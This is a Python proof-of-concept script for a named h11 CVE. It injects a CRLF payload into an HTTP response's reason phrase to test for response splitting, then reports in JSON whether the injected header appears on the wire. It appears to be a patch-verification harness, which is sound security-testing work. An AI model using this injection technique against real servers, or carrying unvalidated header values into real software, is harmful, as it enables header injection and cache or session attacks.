"""PoC for CVE-2025-43859 — h11 HTTP Response Splitting via unvalidated reason phrase."""
import json
import sys
import time

sys.path.insert(0, "/workspace")
import h11

CRLF_PAYLOAD = b"OK\r\nX-Injected: evil\r\n\r\n"

t0 = time.perf_counter()
outcome = "blocked"
raw_output = b""
error_msg = ""

try:
    conn = h11.Connection(our_role=h11.SERVER)
    resp = h11.Response(
        status_code=200,
        reason=CRLF_PAYLOAD,
        headers=[("Content-Type", "text/plain"), ("Content-Length", "4")],
    )
    raw_output = conn.send(resp)
    # If we get here without exception, check whether CRLF made it into the wire
    if b"\r\nX-Injected:" in raw_output:
        outcome = "vulnerable"
    else:
        outcome = "blocked"
except Exception as e:
    error_msg = str(e)
    outcome = "blocked"

elapsed = time.perf_counter() - t0

print(
    json.dumps(
        {
            "schema_version": "1.0",
            "harness_ok": True,
            "outcome": outcome,
            "elapsed_ms": round(elapsed * 1000, 2),
            "injected_header_visible": b"\r\nX-Injected:" in raw_output,
            "error": error_msg,
        }
    )
)
